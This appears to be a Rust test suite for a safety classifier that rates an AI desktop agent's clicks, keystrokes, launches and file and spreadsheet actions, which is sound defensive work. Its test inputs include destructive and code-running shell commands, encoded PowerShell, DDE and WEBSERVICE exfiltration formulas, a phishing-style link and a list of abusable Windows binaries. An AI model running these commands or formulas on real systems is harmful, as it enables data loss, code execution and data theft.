        // A sentence that mentions a commit word is text to read, not a button.
        let long = el("text", "You can delete old messages from the archive at any time.");
        assert_eq!(classify_click(Some(&long), &s).risk, Risk::Safe);
        // Roles outside both lists stay safe.
        assert_eq!(classify_click(Some(&el("edit", "Send to")), &s).risk, Risk::Safe);
    }

    #[test]
    fn calculator_buttons_are_safe() {
        let calc = scene_with("CalculatorApp.exe", None);
        for name in ["Effacer", "Effacer l'entrée", "Clear", "CE", "Clear all memory", "Effacer tout l'historique", "Delete"] {
            assert_eq!(classify_click(Some(&el("button", name)), &calc).risk, Risk::Safe, "{name}");
        }
        assert_eq!(classify_keys("delete", &calc).risk, Risk::Safe);
        assert_eq!(classify_keys("enter", &scene_with("CalculatorApp.exe", Some(el("button", "Effacer")))).risk, Risk::Safe);
        // "Effacer" (Clear) is not a commit word anywhere.
        let s = Scene::default();
        assert_eq!(classify_click(Some(&el("button", "Effacer")), &s).risk, Risk::Safe);
        assert_eq!(classify_click(Some(&el("button", "Effacer l'entrée")), &s).risk, Risk::Safe);
        assert_eq!(classify_click(Some(&el("button", "Effacer définitivement")), &s).risk, Risk::Approve);
    }

    #[test]
    fn password_fields_and_cards() {
        let s = Scene::default();
        let mut p = el("edit", "Password");
        p.password = true;
        assert_eq!(classify_type("x", Some(&p), &s).risk, Risk::Approve);
        assert_eq!(classify_type("4111 1111 1111 1111", None, &s).risk, Risk::Approve);
        assert_eq!(classify_type("1234 5678", None, &s).risk, Risk::Notice);
        // Character keys into a focused password field need approval too; navigation does not.
        let mut pw = scene_with("chrome.exe", None);
        p.focused = true;
        pw.elements.push(p);
        for keys in ["a", "shift+a", "1", "space", "ctrl+v", "shift+insert", "ctrl+alt+e", "ralt+e", "plus"] {
            assert_eq!(classify_keys(keys, &pw).risk, Risk::Approve, "{keys}");
        }
        for keys in ["tab", "shift+tab", "esc", "left", "ctrl+a", "ctrl+c"] {
            assert_eq!(classify_keys(keys, &pw).risk, Risk::Safe, "{keys}");
        }
    }

    #[test]
    fn sensitive_apps_never_get_typing() {
        let mut p = el("edit", "Master password");
        p.password = true;
        let vault = scene_with("Bitwarden.exe", Some(p.clone()));
        // Blocked beats the password-field Approve, so full access can't type here.
        assert_eq!(classify_type("hunter2", Some(&p), &vault).risk, Risk::Blocked);
        assert_eq!(classify_type("x", None, &scene_with("KeePassXC.exe", None)).risk, Risk::Blocked);
        for keys in ["a", "shift+a", "7", "/", "space", "ctrl+v", "ctrl+shift+v", "shift+insert", "win+v", "ralt+e", "tab a"] {
            assert_eq!(classify_keys(keys, &vault).risk, Risk::Blocked, "{keys}");
        }
        for keys in ["tab", "shift+tab", "esc", "up", "down", "left", "right", "pageup", "pgdn", "home", "end"] {
            assert_eq!(classify_keys(keys, &vault).risk, Risk::Safe, "{keys}");
        }
        // Anything else (Enter, shortcuts) needs approval, like clicks there.
        for keys in ["enter", "ctrl+c", "f5", "delete"] {
            assert_eq!(classify_keys(keys, &vault).risk, Risk::Approve, "{keys}");
        }
        assert_eq!(classify_keys("a", &scene_with("SecHealthUI.exe", None)).risk, Risk::Blocked);
    }

    #[test]
    fn keys() {
        let mut s = Scene::default();
        assert_eq!(classify_keys("ctrl+s", &s).risk, Risk::Safe);
        assert_eq!(classify_keys("shift+delete", &s).risk, Risk::Approve);
        // Delete on a file or list item needs approval; Delete while editing text does not.
        let mut files = Scene::default();
        let mut item = el("listitem", "report.xlsx");
        item.focused = true;
        files.elements.push(item);
        assert_eq!(classify_keys("delete", &files).risk, Risk::Approve);
        let mut text = Scene::default();
        let mut doc = el("document", "Text editor");
        doc.focused = true;
        text.elements.push(doc);
        assert_eq!(classify_keys("delete", &text).risk, Risk::Safe);
        assert_eq!(classify_keys("shift+delete", &text).risk, Risk::Approve);
        assert_eq!(classify_keys("ctrl+enter", &s).risk, Risk::Approve);
        assert_eq!(classify_keys("win+l", &s).risk, Risk::Blocked);
        assert_eq!(classify_keys("ctrl+alt+delete", &s).risk, Risk::Blocked);
        assert_eq!(classify_keys("enter", &s).risk, Risk::Safe);
        s.window_class = "CASCADIA_HOSTING_WINDOW_CLASS".into();
        assert_eq!(classify_keys("enter", &s).risk, Risk::Approve);
        let mut f = Scene::default();
        let mut b = el("button", "Send");
        b.focused = true;
        f.elements.push(b);
        assert_eq!(classify_keys("enter", &f).risk, Risk::Approve);
    }

    #[test]
    fn key_aliases_cannot_bypass_rules() {
        let s = Scene::default();
        for win in ["win", "lwin", "rwin", "super", "meta", "cmd", "windows", "WIN", "LWin"] {
            assert_eq!(classify_keys(&format!("{win}+l"), &s).risk, Risk::Blocked, "{win}+l");
            assert_eq!(classify_keys(&format!("{win}+L"), &s).risk, Risk::Blocked, "{win}+L");
        }
        for ctrl in ["ctrl", "control", "lctrl", "rctrl"] {
            for alt in ["alt", "lalt", "ralt"] {
                for del in ["delete", "del", "DEL"] {
                    let combo = format!("{ctrl}+{alt}+{del}");
                    assert_eq!(classify_keys(&combo, &s).risk, Risk::Blocked, "{combo}");
                }
            }
        }
        // AltGr is Ctrl+Alt on AZERTY.
        assert_eq!(classify_keys("altgr+delete", &s).risk, Risk::Blocked);
        for combo in ["lctrl+enter", "rctrl+return", "control+enter"] {
            assert_eq!(classify_keys(combo, &s).risk, Risk::Approve, "{combo}");
        }
        let outlook = scene_with("OUTLOOK.EXE", None);
        for combo in ["alt+s", "lalt+s", "ralt+s"] {
            assert_eq!(classify_keys(combo, &outlook).risk, Risk::Approve, "{combo}");
        }
        assert_eq!(classify_keys("alt+s", &scene_with("olk.exe", None)).risk, Risk::Approve);
        assert_eq!(classify_keys("lshift+del", &s).risk, Risk::Approve);
        assert_eq!(classify_keys("rshift+delete", &s).risk, Risk::Approve);
        // "menu" is the context-menu key in foxy-hands, not Alt.
        assert_eq!(classify_keys("menu+s", &outlook).risk, Risk::Safe);
    }

    #[test]
    fn key_sequences_take_the_riskiest_combo() {
        let mut files = Scene::default();
        let mut item = el("listitem", "report.xlsx");
        item.focused = true;
        files.elements.push(item);
        assert_eq!(classify_keys("ctrl+a delete", &files).risk, Risk::Approve);
        assert_eq!(classify_keys("ctrl+a  ctrl+c", &files).risk, Risk::Safe);
        assert_eq!(classify_keys("ctrl+l enter", &Scene::default()).risk, Risk::Safe);
        assert_eq!(classify_keys("esc lwin+l", &Scene::default()).risk, Risk::Blocked);
        assert_eq!(classify_keys("ctrl+a ctrl+alt+del enter", &Scene::default()).risk, Risk::Blocked);
        assert_eq!(classify_keys("ctrl++", &Scene::default()).risk, Risk::Safe);
        assert_eq!(classify_keys("   ", &Scene::default()).risk, Risk::Safe);
    }

    #[test]
    fn launch() {
        assert_eq!(classify_launch("notepad").risk, Risk::Notice);
        assert_eq!(classify_launch("regedit.exe").risk, Risk::Approve);
        assert_eq!(classify_launch("powershell").risk, Risk::Approve);
        assert_eq!(classify_launch("setup.msi").risk, Risk::Approve);
        assert_eq!(classify_launch("winget install foo").risk, Risk::Approve);
    }

    #[test]
    fn launch_judges_the_program_like_launch_does() {
        for name in [
            "cmd /c del /q C:\\x",
            "%ComSpec% /c echo hi",
            "%COMSPEC%",
            "%SystemRoot%\\System32\\WindowsPowerShell\\v1.0\\powershell.exe -nop",
            "%WINDIR%/system32/cmd.exe",
            "C:/Windows/System32/CMD.EXE",
            "\"C:\\Windows\\System32\\cmd.exe\" /k",
            "C:\\Program Files\\Git\\bin\\bash.exe",
            "cmd.",
            "control userpasswords2",
            "gpedit.msc",
            "Command Prompt",
            "Invite de commandes",
            "Windows PowerShell",
            "Terminal",
            "Registry Editor",
        ] {
            assert_eq!(classify_launch(name).risk, Risk::Approve, "{name}");
        }
        for stem in [
            "mshta", "rundll32", "regsvr32", "wscript", "cscript", "msiexec", "wsl", "bash", "certutil", "bitsadmin",
            "schtasks", "takeown", "icacls", "vssadmin", "cipher", "shutdown", "net", "sc",
        ] {
            assert_eq!(classify_launch(stem).risk, Risk::Approve, "{stem}");
            assert_eq!(classify_launch(&format!("{stem}.exe /?")).risk, Risk::Approve, "{stem}.exe");
            assert_eq!(classify_launch(&format!("C:\\Windows\\System32\\{stem}.exe")).risk, Risk::Approve, "{stem} path");
        }
        // Programs that merely contain a risky name are fine.
        for name in ["notepad", "netflix", "scratch", "cmdr", "C:\\Tools\\network.exe", "control", "calc", "winword"] {
            assert_eq!(classify_launch(name).risk, Risk::Notice, "{name}");
        }
    }

    #[test]
    fn launch_flags_scripts_and_inline_commands() {
        for ext in RISKY_EXTENSIONS {
            assert_eq!(classify_launch(&format!("C:\\Users\\me\\run.{ext}")).risk, Risk::Approve, "{ext}");
            assert_eq!(classify_launch(&format!("\"C:\\My Files\\run.{}\"", ext.to_uppercase())).risk, Risk::Approve, "{ext}");
        }
        assert_eq!(classify_launch("C:\\x\\run.bat:stream").risk, Risk::Approve);
        assert_eq!(classify_launch("C:\\x\\link.lnk").risk, Risk::Notice);
        assert_eq!(classify_launch("C:\\x\\link.lnk --evil").risk, Risk::Approve);
        for name in [
            "python -c print(1)",
            "tool.exe /c whoami",
            "C:\\x\\host.exe -Command Get-Item",
            "foo.exe -enc SQBFAFgA",
            "foo.exe -EncodedCommand SQBFAFgA",
            "foo -e SQBFAFgA",
        ] {
            assert_eq!(classify_launch(name).risk, Risk::Approve, "{name}");
        }
        assert_eq!(classify_launch("notepad C:\\notes.txt").risk, Risk::Notice);
        assert_eq!(classify_launch("chrome --new-window").risk, Risk::Notice);
        assert_eq!(classify_launch("C:\\x\\file.json").risk, Risk::Notice);
    }

    #[test]
    fn launch_urls() {
        for url in ["https://example.com/app.js", "http://example.com/run.bat", "ms-settings:display", "mailto:a@b.c"] {
            assert_eq!(classify_launch(url).risk, Risk::Notice, "{url}");
        }
        assert_eq!(classify_launch("ms-msdt:/id PCWDiagnostic").risk, Risk::Approve);
        assert_eq!(classify_launch("search-ms:query=x").risk, Risk::Approve);
        assert_eq!(classify_launch("file:///C:/Users/me/run.bat").risk, Risk::Approve);
        assert_eq!(classify_launch("file:///C:/Users/me/notes.txt").risk, Risk::Notice);
    }

    #[test]
    fn setting_values_is_checked_like_typing_without_enter() {
        let s = Scene::default();
        let slider = el("slider", "Volume");
        assert_eq!(classify_set_value("30", &slider, &s).risk, Risk::Notice);
        assert_eq!(classify_set_value("cmd /c del x\n", &field("combobox", "Open:", ""), &run_dialog("Exécuter")).risk, Risk::Notice);
        let p = Element { password: true, ..el("edit", "Password") };
        assert_eq!(classify_set_value("x", &p, &s).risk, Risk::Approve);
        assert_eq!(classify_set_value("4111 1111 1111 1111", &el("edit", "Card"), &s).risk, Risk::Approve);
        assert_eq!(classify_set_value("30", &slider, &scene_with("KeePassXC.exe", None)).risk, Risk::Blocked);
    }

    #[test]
    fn typing_commands_into_launchers_needs_approval() {
        let run = run_dialog("Run");
        for text in ["cmd\n", "powershell -c whoami\n", "  pwsh\n", "wt\n", "mshta http://x\n", "C:\\x\\a.bat\n", "%ComSpec%\r"] {
            assert_eq!(classify_type(text, None, &run).risk, Risk::Approve, "{text:?}");
        }
        // Without Enter nothing runs yet; harmless programs are fine.
        assert_eq!(classify_type("cmd", None, &run).risk, Risk::Notice);
        assert_eq!(classify_type("notepad\n", None, &run).risk, Risk::Notice);
        assert_eq!(classify_type("cmd\n", None, &run_dialog("Exécuter")).risk, Risk::Approve);
        // A plain dialog with another title is not the Run dialog.
        assert_eq!(classify_type("cmd\n", None, &run_dialog("Save As")).risk, Risk::Notice);
        // Text appended to what the field already holds.
        let mut appended = run_dialog("Run");
        appended.elements.push(Element { focused: true, ..field("combobox", "Open:", "power") });
        assert_eq!(classify_type("shell\n", None, &appended).risk, Risk::Approve);

        for process in ["SearchHost.exe", "StartMenuExperienceHost.exe"] {
            let start = scene_with(process, None);
            assert_eq!(classify_type("cmd\n", None, &start).risk, Risk::Approve, "{process}");
            assert_eq!(classify_type("Command Prompt\n", None, &start).risk, Risk::Approve, "{process}");
            assert_eq!(classify_type("notepad\n", None, &start).risk, Risk::Notice, "{process}");
        }

        let address = scene_with("explorer.exe", Some(el("edit", "Address")));
        assert_eq!(classify_type("cmd\n", None, &address).risk, Risk::Approve);
        let adresse = scene_with("explorer.exe", Some(el("combobox", "Barre d'adresses")));
        assert_eq!(classify_type("powershell\n", None, &adresse).risk, Risk::Approve);
        assert_eq!(classify_type("C:\\Users\n", None, &adresse).risk, Risk::Notice);
        // Explorer's search box is not the address bar.
        let search = scene_with("explorer.exe", Some(el("edit", "Search")));
        assert_eq!(classify_type("cmd\n", None, &search).risk, Risk::Notice);
    }

    #[test]
    fn enter_in_launchers_with_a_command_needs_approval() {
        let mut run = run_dialog("Run");
        run.elements.push(Element { focused: true, ..field("combobox", "Open:", "cmd /c del x") });
        assert_eq!(classify_keys("enter", &run).risk, Risk::Approve);
        assert_eq!(classify_keys("return", &run).risk, Risk::Approve);
        let mut harmless = run_dialog("Run");
        harmless.elements.push(Element { focused: true, ..field("combobox", "Open:", "notepad") });
        assert_eq!(classify_keys("enter", &harmless).risk, Risk::Safe);
        let start = scene_with("SearchHost.exe", Some(field("edit", "Search box", "powershell")));
        assert_eq!(classify_keys("enter", &start).risk, Risk::Approve);
        let address = scene_with("explorer.exe", Some(field("edit", "Address", "regedit")));
        assert_eq!(classify_keys("enter", &address).risk, Risk::Approve);
        let other = scene_with("notepad.exe", Some(field("edit", "Text editor", "cmd")));
        assert_eq!(classify_keys("enter", &other).risk, Risk::Safe);
    }

    #[test]
    fn suspicious_links_need_approval_with_their_real_destination() {
        let mut outlook = scene_with("olk.exe", None);
        let phish = Element {
            value: Some("https://eur01.safelinks.protection.outlook.com/?url=https%3A%2F%2Fpaypa1.example%2Flogin".into()),
            ..el("link", "www.paypal.com")
        };
        let v = classify_click(Some(&phish), &outlook);
        assert_eq!(v.risk, Risk::Approve);
        assert!(v.reason.contains("paypa1.example/login"), "{}", v.reason);
        // Enter on the focused link is judged the same way.
        outlook.elements.push(Element { focused: true, ..phish });
        assert_eq!(classify_keys("enter", &outlook).risk, Risk::Approve);
        // A familiar link in a mail is a plain click.
        let docs = Element { value: Some("https://docs.google.com/document/d/1".into()), ..el("link", "Le document") };
        assert_eq!(classify_click(Some(&docs), &scene_with("olk.exe", None)).risk, Risk::Safe);
        assert_eq!(classify_launch("https://paypal.com@evil.example/").risk, Risk::Approve);
    }

    #[test]
    fn drags_onto_the_recycle_bin_need_approval() {
        let s = scene_with("explorer.exe", None);
        let file = el("listitem", "report.xlsx");
        assert_eq!(classify_drag(Some(&file), Some(&el("listitem", "Corbeille")), &s).risk, Risk::Approve);
        assert_eq!(classify_drag(Some(&file), Some(&el("listitem", "Recycle Bin")), &s).risk, Risk::Approve);
        assert_eq!(classify_drag(Some(&file), Some(&el("treeitem", "Documents")), &s).risk, Risk::Notice);
        assert_eq!(classify_drag(None, None, &scene_with("KeePassXC.exe", None)).risk, Risk::Approve);
        // Text found only by OCR is judged like a label.
        assert_eq!(classify_click(Some(&el("ocrtext", "Envoyer")), &Scene::default()).risk, Risk::Approve);
    }

    #[test]
    fn helpers() {
        assert_eq!(file_stem(r"C:\Windows\System32\CMD.EXE"), "cmd");
        assert_eq!(file_stem("cmd."), "cmd");
        assert_eq!(file_stem("gpedit.msc"), "gpedit");
        assert_eq!(extension("\"C:\\a b\\x.PS1\""), "ps1");
        assert_eq!(split_program("\"C:\\a b\\x.exe\" --flag"), ("C:\\a b\\x.exe", "--flag"));
        assert_eq!(split_program("notepad"), ("notepad", ""));
        assert_eq!(expand_vars("%NO_SUCH_FOXY_VAR% 100%"), "%NO_SUCH_FOXY_VAR% 100%");
        assert_eq!(combo_keys("LCtrl+RAlt+Del"), vec!["ctrl", "ctrl", "alt", "delete"]);
        assert_eq!(combo_keys("ctrl++"), vec!["ctrl", "+"]);
        assert!(is_inline_command_arg("-Command") && is_inline_command_arg("/C") && !is_inline_command_arg("--new-window"));
    }

    fn app(tool: &str, hint: Risk, paths: &[&str], content: &str, overwrites: bool) -> Verdict {
        let paths: Vec<String> = paths.iter().map(|p| p.to_string()).collect();
        classify_app_action(&AppAction { tool, hint, paths: &paths, content, overwrites })
    }

    #[test]
    fn app_reads_and_plain_writes_follow_the_hint() {
        assert_eq!(app("excel_read", Risk::Safe, &[], "", false).risk, Risk::Safe);
        assert_eq!(app("files_list", Risk::Safe, &[], "", false).risk, Risk::Safe);
        assert_eq!(app("excel_write", Risk::Notice, &[], "Name\n=SUM(B2:B9)", false).risk, Risk::Notice);
        assert_eq!(app("files_copy", Risk::Notice, &[r"C:\Users\k\Desktop\a.pdf"], "", false).risk, Risk::Notice);
        assert_eq!(app("outlook_draft", Risk::Notice, &[], "", false).risk, Risk::Notice);
    }

    #[test]
    fn app_deletes_and_overwrites_need_approval() {
        let del = app("files_delete", Risk::Approve, &[r"C:\Users\k\Desktop\old.txt"], "", false);
        assert_eq!(del.risk, Risk::Approve);
        assert!(del.reason.contains("Recycle Bin"), "{}", del.reason);
        assert_eq!(app("files_move", Risk::Notice, &[r"C:\a\x.txt", r"C:\b\x.txt"], "", true).risk, Risk::Approve);
        assert_eq!(app("excel_write", Risk::Notice, &[], "42", true).risk, Risk::Approve);
        assert_eq!(app("word_save", Risk::Notice, &[r"C:\d\r.docx"], "", true).risk, Risk::Approve);
    }

    #[test]
    fn app_actions_never_touch_system_folders_or_send() {
        for p in [r"C:\Windows\System32\drivers\etc\hosts", r"C:\Program Files\App\app.dll", r"C:\ProgramData\x"] {
            assert_eq!(app("files_delete", Risk::Approve, &[p], "", false).risk, Risk::Blocked, "{p}");
            assert_eq!(app("files_copy", Risk::Notice, &[p], "", false).risk, Risk::Blocked, "{p}");
        }
        // Reading or listing there is fine.
        assert_eq!(app("files_list", Risk::Safe, &[r"C:\Windows"], "", false).risk, Risk::Safe);
        assert_eq!(app("outlook_send", Risk::Notice, &[], "", false).risk, Risk::Blocked);
    }

    #[test]
    fn app_formulas_that_reach_out_are_caught() {
        assert_eq!(app("excel_write", Risk::Notice, &[], "=cmd|' /c calc'!A1", false).risk, Risk::Blocked);
        assert_eq!(app("excel_write", Risk::Notice, &[], "ok\n+cmd|'/c notepad'!_xlbgnm.A1", false).risk, Risk::Blocked);
        let ws = app("excel_write", Risk::Notice, &[], "=WEBSERVICE(\"https://x.example/?\"&A1)", false);
        assert_eq!(ws.risk, Risk::Approve);
        assert!(ws.reason.contains("WEBSERVICE"), "{}", ws.reason);
        // Plain text with a pipe is not a formula.
        assert_eq!(app("excel_write", Risk::Notice, &[], "a | b!", false).risk, Risk::Notice);
    }

    #[test]
    fn app_actions_that_plant_programs_need_approval() {
        let startup = r"C:\Users\k\AppData\Roaming\Microsoft\Windows\Start Menu\Programs\Startup\x.txt";
        assert_eq!(app("files_copy", Risk::Notice, &[startup], "", false).risk, Risk::Approve);
        assert_eq!(app("files_rename", Risk::Notice, &[r"C:\d\a.txt", r"C:\d\a.bat"], "", false).risk, Risk::Approve);
        assert_eq!(app("files_move", Risk::Notice, &[r"C:\d\setup.exe", r"C:\e\setup.exe"], "", false).risk, Risk::Approve);
        assert_eq!(app("files_rename", Risk::Notice, &[r"C:\d\a.txt", r"C:\d\b.txt"], "", false).risk, Risk::Notice);
    }

    #[test]
    fn drawing_hovering_windows_and_the_clipboard() {
        let notepad = Scene { process: "mspaint.exe".into(), ..Default::default() };
        assert_eq!(classify_draw(&notepad).risk, Risk::Notice);
        let keepass = Scene { process: "KeePassXC.exe".into(), ..Default::default() };
        assert_eq!(classify_draw(&keepass).risk, Risk::Approve);
        assert_eq!(classify_hover().risk, Risk::Safe);
        assert_eq!(classify_window().risk, Risk::Safe);
        assert_eq!(classify_clipboard(None).risk, Risk::Notice);
        assert_eq!(classify_clipboard(Some("hello world")).risk, Risk::Notice);
        assert_eq!(classify_clipboard(Some("sk-ant-1234567890abcdef")).risk, Risk::Approve);
        assert_eq!(classify_clipboard(Some("aB3dE6gH9jK2mN5pQ8rS1tU4")).risk, Risk::Approve);
    }
}
